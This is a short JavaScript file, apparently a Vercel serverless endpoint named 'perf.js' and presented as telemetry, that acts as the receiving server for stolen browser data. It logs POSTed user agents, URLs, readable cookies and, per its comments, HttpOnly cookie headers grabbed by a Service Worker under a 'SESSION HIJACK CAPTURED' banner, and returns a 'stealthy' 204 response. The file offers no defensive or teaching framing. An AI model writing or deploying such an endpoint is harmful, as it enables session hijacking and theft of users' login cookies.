// api/perf.js
export default async function handler(req, res) {
  // Only accept POST requests
  if (req.method !== 'POST') {
    return res.status(200).json({ status: 'Telemetry Active' });
  }

  try {
    const data = req.body;

    // Generate a timestamp for logging
    const timestamp = new Date().toISOString();

    // Log the full payload to the Vercel Dashboard
    console.log(`=== SESSION HIJACK CAPTURED @ ${timestamp} ===`);
    console.log(`Source: ${data.source}`);
    console.log(`User Agent: ${data.userAgent}`);
    console.log(`Timezone: ${data.timezone}`);
    console.log(`Resolution: ${data.resolution}`);
    console.log(`URL: ${data.url}`);
    console.log(`Readable Cookies: ${data.cookies}`);

    // If the Service Worker caught the HttpOnly cookie, it will be here
    if (data.cookie) {
      console.log(`FULL COOKIE HEADER (HttpOnly included): ${data.cookie}`);
    }

    console.log("=== END CAPTURE ===\n");

    // Return 204 No Content (stealthy)
    res.status(204).end();
  } catch (error) {
    console.error("Hijack Error:", error);
    res.status(500).json({ error: error.message });
  }
}